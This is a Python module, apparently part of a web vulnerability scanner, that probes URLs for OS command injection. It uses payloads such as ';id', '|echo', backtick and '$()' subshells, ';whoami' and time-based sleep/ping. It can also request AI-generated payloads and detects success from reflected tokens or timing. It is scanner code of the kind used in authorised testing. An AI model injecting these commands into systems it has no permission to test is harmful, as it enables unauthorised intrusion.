# vuln/cmd_injection.py — Command Injection
import secrets
import time

from vuln.base import TestadorBase, Resultado, payload_seguro, montar_sessao

payloads_base = [
    {"valor": ";echo AURA_PWNED", "tecnica": "semicolon echo"},
    {"valor": "|echo AURA_PWNED", "tecnica": "pipe echo"},
    {"valor": "&echo AURA_PWNED", "tecnica": "ampersand echo"},
    {"valor": "`echo AURA_PWNED`", "tecnica": "backtick echo"},
    {"valor": "$(echo AURA_PWNED)", "tecnica": "subshell echo"},
    {"valor": ";id", "tecnica": "semicolon id"},
    {"valor": "|id", "tecnica": "pipe id"},
    {"valor": ";whoami", "tecnica": "semicolon whoami"},
    {"valor": ";sleep 3", "tecnica": "time-based sleep"},
    {"valor": "|ping -c 3 127.0.0.1", "tecnica": "time-based ping"},
]


class TestadorCmdInjection(TestadorBase):
    tipo = "Command Injection"
    cwe = "CWE-78"
    severidade = "HIGH"
    payloads_base = payloads_base

    def testar(self, url, baseline, usar_ia=True):
        resultados = []
        payloads = list(self.payloads_base)
        if usar_ia:
            ia = self._pedir_payloads_ia(url, "cmd")
            vistos = {p["valor"] for p in payloads}
            for p in ia:
                v = p.get("valor", "")
                if v and v not in vistos:
                    payloads.append({"valor": v, "tecnica": p.get("tecnica", "ia")})
                    vistos.add(v)

        total = len(payloads)
        for i, p in enumerate(payloads, 1):
            valor = p["valor"]
            tecnica = p.get("tecnica", "")
            if not payload_seguro(valor):
                self._imprimir(i, total, tecnica, False)
                continue

            token = f"aura{secrets.token_hex(4)}"
            payload_real = valor.replace("AURA_PWNED", token)
            test_url = self._injetar(url, payload_real)

            try:
                resp, dt = self._fazer_requisicao(test_url)
            except Exception:
                self._imprimir(i, total, tecnica, False)
                continue

            corpo = resp.text or ""
            funcionou = False
            evidencia = ""
            score = 0

            # 1) token único refletido → execução comprovada
            if token in corpo:
                funcionou = True
                evidencia = f"Token '{token}' executado e refletido"
                score = 95
            # 2) saída de id
            elif "uid=" in corpo and "gid=" in corpo:
                if baseline is None or "uid=" not in baseline.body_sample:
                    funcionou = True
                    evidencia = "Saída de 'id' (uid=...gid=...) na resposta"
                    score = 95
            # 3) saída de whoami (heurística: linha curta com nome de usuário)
            elif "whoami" in valor.lower():
                if baseline and resp.text and len(resp.text) != baseline.body_len:
                    if resp.text.strip() in ("root", "www-data", "apache", "nginx", "user"):
                        funcionou = True
                        evidencia = f"Saída de whoami: {resp.text.strip()}"
                        score = 90
            # 4) time-based
            elif ("sleep" in valor.lower() or "ping" in valor.lower()):
                if baseline and baseline.elapsed > 0 and (dt - baseline.elapsed) > 2.5:
                    funcionou = True
                    evidencia = f"Time-based: {dt:.2f}s vs baseline {baseline.elapsed:.2f}s"
                    score = 90

            self._imprimir(i, total, tecnica, funcionou, score if funcionou else None)

            if funcionou:
                resultados.append(Resultado(
                    tipo=self.tipo, payload=valor, tecnica=tecnica,
                    funcionou=True, score=score, evidencia=evidencia,
                    url_testada=test_url, status_http=resp.status_code,
                    tempo_ms=int(dt * 1000), cwe=self.cwe, severidade=self.severidade,
                ))
            time.sleep(0.25)
        return resultados


if __name__ == "__main__":
    import sys
    from vuln.base import Baseline, montar_sessao
    url = sys.argv[1] if len(sys.argv) > 1 else input("URL: ")
    s = montar_sessao()
    b = Baseline.capturar(s, url)
    for r in TestadorCmdInjection(s).testar(url, b, usar_ia=False):
        print(r)